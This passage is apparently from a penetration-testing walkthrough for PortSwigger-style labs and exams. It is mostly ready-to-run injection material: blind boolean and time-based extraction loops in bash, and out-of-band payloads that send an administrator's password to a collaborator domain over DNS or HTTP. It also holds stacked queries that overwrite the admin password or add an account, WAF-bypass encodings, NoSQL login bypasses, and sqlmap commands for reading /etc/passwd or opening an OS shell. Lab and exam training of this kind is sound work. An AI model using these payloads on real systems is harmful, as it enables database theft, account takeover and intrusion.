-- Same idea, built from character codes instead of hex
CHAR(97,100,109,105,110)                                  MySQL / SQLite — multi-argument CHAR
CHAR(97)+CHAR(100)+CHAR(109)+CHAR(105)+CHAR(110)          SQL Server — CHAR takes one code at a time
CHR(97)||CHR(100)||CHR(109)||CHR(105)||CHR(110)           PostgreSQL / Oracle

-- Stack two columns into the one visible UNION slot
CONCAT(<COLUMN1>,0x3a,<COLUMN2>)                          MySQL (0x3a is a literal colon)
<COLUMN1>+':'+<COLUMN2>                                   SQL Server
<COLUMN1>||':'||<COLUMN2>                                 PostgreSQL / Oracle / SQLite

-- Dump every row of a column in one response (small/medium tables only)
GROUP_CONCAT(<COLUMN> SEPARATOR 0x0a)                                 MySQL
STRING_AGG(<COLUMN>, CHAR(10))                                        SQL Server
STRING_AGG(<COLUMN>, chr(10))                                         PostgreSQL
LISTAGG(<COLUMN>, CHR(10)) WITHIN GROUP (ORDER BY <COLUMN>)           Oracle
group_concat(<COLUMN>, char(10))                                      SQLite

-- Normalise case/whitespace before comparing a guessed value
LOWER(TRIM(<COLUMN>)) = LOWER(TRIM('<guess>'))             identical syntax on all five

-- Cast a numeric-looking string so sorting/filtering behaves
CAST(<COLUMN> AS SIGNED)        MySQL
CAST(<COLUMN> AS INT)           SQL Server / PostgreSQL
TO_NUMBER(<COLUMN>)             Oracle
CAST(<COLUMN> AS INTEGER)       SQLite (type affinity may already coerce this silently)

-- Split a delimited value and read one token
SUBSTRING_INDEX(<COLUMN>,',',1)                                                                       MySQL — first token before the 1st comma
SPLIT_PART(<COLUMN>,',',1)                                                                            PostgreSQL — 1-indexed
REGEXP_SUBSTR(<COLUMN>,'[^,]+',1,1)                                                                   Oracle — 1st occurrence
SELECT value FROM STRING_SPLIT(<COLUMN>,',',1) ORDER BY ordinal OFFSET 0 ROWS FETCH NEXT 1 ROWS ONLY  SQL Server 2022+
```

---

## Blind boolean manual bank

Fallback only — reach for this when sqlmap is confirmed unavailable, never as the default path (hand this to block I of the walkthrough instead).

```bash
# Binary search one character at a time (ASCII 32-126), aimed at ONE value only
VAL=""
for pos in $(seq 1 20); do
  lo=32; hi=126
  while [ $lo -lt $hi ]; do
    mid=$(( (lo + hi + 1) / 2 ))
    code=$(curl -sk -o /dev/null -w "%{size_download}" --data-urlencode "<PARAM>=1' AND ASCII(SUBSTRING((SELECT @@version),$pos,1))>=$mid-- -" -G "<SCHEME>://<VHOST>/<URL>")
    base=$(curl -sk -o /dev/null -w "%{size_download}" --data-urlencode "<PARAM>=1' AND 1=2-- -" -G "<SCHEME>://<VHOST>/<URL>")
    if [ "$code" != "$base" ]; then lo=$mid; else hi=$((mid-1)); fi
  done
  [ $lo -eq 32 ] && break
  VAL="$VAL$(printf \\$(printf '%03o' $lo))"
done
echo "$VAL"
```

> Each character costs ~7 requests (log2 of the 32–126 range). A 20-character value is ~140 requests — minutes, not hours, but still far slower than `sqlmap --technique=B`. Use it only to answer the one value a question names, never to dump a table.

---

## Blind time payload bank

```text
' AND SLEEP(5)-- -                                       (MySQL)
' AND IF(1=1,SLEEP(5),0)-- -                               (MySQL, conditional)
'; WAITFOR DELAY '0:0:5'-- -                               (MSSQL)
'; IF (1=1) WAITFOR DELAY '0:0:5'-- -                       (MSSQL, conditional)
' AND pg_sleep(5)-- -                                      (PostgreSQL)
' AND CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END-- -   (PostgreSQL, conditional)
' AND 1=dbms_pipe.receive_message(('a'),5)-- -              (Oracle, no special privilege needed)
' AND (SELECT COUNT(*) FROM all_users t1,all_users t2,all_users t3)>0-- -   (SQLite/engines without native sleep — heavy cartesian join as a delay)
```

## Time-based manual extraction

Last resort — only when boolean and error both gave nothing (walkthrough block H). Bounded to one value, never a full table.

```bash
VAL=""
for pos in $(seq 1 20); do
  lo=32; hi=126
  while [ $lo -lt $hi ]; do
    mid=$(( (lo + hi + 1) / 2 ))
    t=$(curl -sk -o /dev/null -w "%{time_total}" --data-urlencode "<PARAM>=1' AND IF(ASCII(SUBSTRING((SELECT @@version),$pos,1))>=$mid,SLEEP(3),0)-- -" -G "<SCHEME>://<VHOST>/<URL>")
    awk -v t="$t" 'BEGIN{exit !(t>2.5)}' && lo=$mid || hi=$((mid-1))
  done
  [ $lo -eq 32 ] && break
  VAL="$VAL$(printf \\$(printf '%03o' $lo))"
done
echo "$VAL"
```

> At ~3s per comparison and ~7 comparisons per character, a 10-character value costs roughly 3–4 minutes. Budget accordingly, and confirm the engine (block D) first — a sleep function from the wrong engine silently returns fast every time and looks like "value not found".

---

## Advanced techniques seen in PortSwigger labs

Everything in this section is still `WSTG-INPV-05` — these are the sub-techniques PortSwigger's Web Security Academy tests individually, where the walkthrough's blocks compress them into "union/error/blind". Reach for a sub-section here when a question's phrasing matches it.

### Second-order SQL injection

The payload lands safely in one request (often a parameterised `INSERT`) and only breaks a query later, when a *different* feature reads that stored value back into SQL unsafely — a changed username showing up in a "change password" query, a saved search term reused in a report, a profile field echoed into an admin lookup.

**Test for it:** inject through any feature that stores a value (registration, profile update, "save this search") without necessarily breaking anything there, then walk every other feature that might read that value back (password reset, admin panel, exports, notifications) and watch for the delayed effect. A clean save followed by a broken second feature is the signature.

### Out-of-band exfiltration cookbook

The data-bearing version of the walkthrough's OOB last resort — embed the stolen value as a DNS label an attacker-controlled collaborator server will log, instead of relying on content or timing. `<COLLAB>` is the Burp Collaborator (or `oastify.com`-style) domain.

```text
-- Oracle, DNS-based (usually no ACL grant needed)
' UNION SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT password FROM users WHERE username='administrator')||'.<COLLAB>') FROM dual-- -

-- Oracle, HTTP-based (needs a network ACL grant on 11g+)
' UNION SELECT UTL_HTTP.REQUEST('http://'||(SELECT password FROM users WHERE username='administrator')||'.<COLLAB>/') FROM dual-- -

-- SQL Server (stacked query required)
'; EXEC master..xp_dirtree '\\'+(SELECT password FROM users WHERE username='administrator')+'.<COLLAB>\a'-- -

-- MySQL, Windows-hosted only (needs FILE privilege)
' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\',(SELECT password FROM users LIMIT 1),'.<COLLAB>\\a'))-- -

-- PostgreSQL (needs the dblink extension and a privileged role)
'; SELECT dblink_connect('host='||(SELECT password FROM users LIMIT 1)||'.<COLLAB> port=5432 dbname=x user=x password=x')-- -
```

⚠ A DNS label only allows `a-z`, `0-9` and `-`, and is capped at 63 characters — hex-encode the value first (see *Common parsing and extraction operations*) if it can contain anything else, and split it across more than one lookup if it is long.

### Conditional error vs conditional response

The blind boolean bank assumes the *content* visibly differs between true and false. Some apps suppress that — same page either way — but still throw an unhandled exception (a `500`, a generic error page) only when the injected condition is true. That is a second, distinct blind oracle: not "does the content differ" but "does an error fire".

```text
' AND (SELECT CASE WHEN (<condition>) THEN 1/0 ELSE 1 END)=1-- -                         MySQL / SQL Server / PostgreSQL
' AND (SELECT CASE WHEN (<condition>) THEN TO_CHAR(1/0) ELSE '1' END FROM dual)='1'-- -   Oracle
```

Use it exactly like the boolean bank above — confirm once, then hand off to sqlmap the same way.

### Stacked queries

A second, semicolon-separated statement in the same request — not a subquery, a whole new `INSERT`/`UPDATE`/`EXEC`. This is what makes SQL Server's OOB trick and `xp_cmdshell` reachable, and it is also what the `S` in sqlmap's `--technique=BEUSQ` tests for.

```text
'; UPDATE users SET password='hacker' WHERE username='administrator'-- -
'; INSERT INTO users(username,password) VALUES ('hacker','hacker')-- -
```

⚠ SQL Server supports this natively and reliably. MySQL/PostgreSQL only allow it if the application's driver explicitly enables multi-statement execution (often off by default — PDO's emulated prepares off, `mysqli` without `multi_query`). Oracle and SQLite effectively don't support it through a single query call. Never run a destructive stacked statement (`DROP`, an unscoped `UPDATE`/`DELETE`) against a shared or exam target — read-only confirmation first, every time.

### Filter and WAF bypass quick reference

Only worth reaching for once the walkthrough's clean probe is actually being blocked or rewritten — not a default step.

| Technique | Example | Notes |
|---|---|---|
| Alternative comment styles | `-- -`, `#`, `/* */` | MySQL accepts all three; the others mostly accept `--`/`/* */` only |
| Version-gated inline execution (MySQL only) | `/*!50000UNION*/ /*!50000SELECT*/` | Only runs on MySQL ≥ the stated version — invisible to a filter that just sees a comment |
| Case variation | `UnIoN SeLeCt` | Defeats a case-sensitive keyword blacklist |
| Whitespace alternatives | `/**/`, tab (`%09`), newline (`%0a`), or parentheses instead of a space in MySQL (`UNION(SELECT(1))`) | Defeats a filter that only strips literal spaces |
| Double URL-encoding | `%2527` for `'` | Defeats a filter that decodes the input once before inspecting it |
| XML entity encoding (XML request bodies only) | `&apos;` for `'`, `&amp;` for `&` | Bypasses a filter inspecting the raw string before the XML parser resolves entities — PortSwigger's "SQL injection with filter bypass via XML encoding" lab pattern |

---

## sqlmap flag reference

```bash
# Baseline safe run, every time
sqlmap -r <REQ_FILE> -p <PARAM> --batch --technique=BEUSQ --risk=1 --threads=2 --proxy=http://127.0.0.1:8080

# Escalate once, only if the baseline finds nothing
sqlmap -r <REQ_FILE> -p <PARAM> --batch --technique=BEUSQ --risk=1 --threads=2 --level=3 --risk=2

# Skip re-fingerprinting once the engine is already known (faster)
sqlmap -r <REQ_FILE> -p <PARAM> --batch --technique=BEUSQ --risk=1 --threads=2 --dbms=<ENGINE>

# A stuck/aborted previous run (cached fingerprint from an earlier attempt)
sqlmap -r <REQ_FILE> -p <PARAM> --batch --flush-session

# Scoped dump — only the column the question names
sqlmap -r <REQ_FILE> -p <PARAM> --batch --technique=BEUSQ --risk=1 --threads=2 -D <DB> -T <TABLE> -C <COLUMN> --dump

# Current user and privileges, when a question asks "which user runs the query"
sqlmap -r <REQ_FILE> -p <PARAM> --batch --technique=BEUSQ --risk=1 --threads=2 --current-user --is-dba

# Read a file through the DB engine (only if a question explicitly asks for file content via SQLi)
sqlmap -r <REQ_FILE> -p <PARAM> --batch --technique=BEUSQ --risk=1 --threads=2 --file-read=/etc/passwd
```

| Flag | Meaning |
|---|---|
| `--technique=BEUSQ` | Boolean, Error, Union, Stacked, inline Query — every safe technique except `T` (time-based) |
| `--risk=1` | No OR-based or heavy payloads that could alter data. Never raise past `2` on a shared exam target |
| `--level=1`–`5` | How many injection points per request sqlmap tries (headers, cookies, more payload variants). Raise once, to `3`, before giving up |
| `--threads=2` | Keeps the exam VM from freezing. Never raise it |
| `--batch` | Accepts every default prompt — required since nothing can be typed interactively through the saved transcript workflow |
| `-p <PARAM>` | Pins sqlmap to one field instead of retesting the whole request |
| `--proxy=http://127.0.0.1:8080` | Routes sqlmap traffic through Burp, so the run is in your HTTP history as evidence |
| `--flush-session` | Clears a cached fingerprint from a previous aborted run on the same target |
| `--current-db` / `--banner` / `--current-user` / `--is-dba` | One-shot facts, often all a question needs — cheaper than a full dump |
| `--os-shell` | Drops to an OS shell through the DB engine. Rare in this phase's question style and riskier on a shared target — only if a question explicitly asks for OS-level access |

**Why `T` stays out of `--technique`:** sqlmap's default technique set includes time-based blind, which fires one sleep-delayed request per comparison. On a shared exam network that is both slow and a stability risk — a stacked or looping time-based run is the freeze scenario the guideline warns about. Excluding it costs nothing when boolean, error, or union already works; see the walkthrough's block H for the one case where timing is genuinely the only oracle.

---

## NoSQL payload bank

Only when a concrete symptom names a non-relational backend (walkthrough block J) — not a default check.

```text
# Login bypass, operator injection (MongoDB via Express/Mongoose)
?username=admin&password[$ne]=x
?username[$ne]=&password[$ne]=
{"username":"admin","password":{"$ne": null}}
{"username":{"$ne": null},"password":{"$ne": null}}

# $where / $regex for blind-style boolean confirmation
{"username":"admin","password":{"$regex": "^a"}}
{"$where": "this.password.length > 0"}

# $gt / $lt for numeric fields
?id[$gt]=0

# JSON injection into a string-built query (rare, app-specific)
admin", "password": "x" } , { "$or": [ { } ] } , { "ignore": "
```

> No sqlmap-equivalent exists by default — `--dbms=mongodb` is NOT a real sqlmap target; manual testing is the only path. NoSQLMap ⚠️ exists but is unconfirmed on the exam image; do not plan around it.

---

## Tool fallbacks

Kali's defaults (Burp Repeater, curl, sqlmap) cover every technique in this phase. These are optional accelerators only — confirm with `command -v <tool>` before relying on one.

| Tool | Purpose | Fallback |
|---|---|---|
| sqlmap | Automated detection, fingerprinting and dump | The manual payload banks above, by hand in Burp Repeater |
| `jsql-injection` ⚠️ | GUI-driven injection and dump | sqlmap, same flags |
| NoSQLMap ⚠️ | Automated NoSQL injection | The NoSQL payload bank above, by hand |
| Burp Intruder | Bulk payload sweep across many parameters at once | The bulk curl loop under *Detection probe variants* (Community's Intruder is throttled) |

---

## Reading output

```bash
# Diff two saved responses quickly
diff /tmp/true.html /tmp/false.html

# Grep an error signature straight out of a saved response
grep -iE "sql syntax|unclosed quotation|syntax error at or near|ORA-[0-9]{5}|unrecognized token" /tmp/r.html

# sqlmap's own log, to confirm which technique and engine it used without re-reading the whole run
grep -iE "the back-end DBMS is|type:.*technique:|payload:" recon/sqlmap-<NAME>.log

# Response-time check for a single timing probe
curl -sk -o /dev/null -w "%{time_total}\n" --data-urlencode "<PARAM>=<PAYLOAD>" -G "<SCHEME>://<VHOST>/<URL>"
```
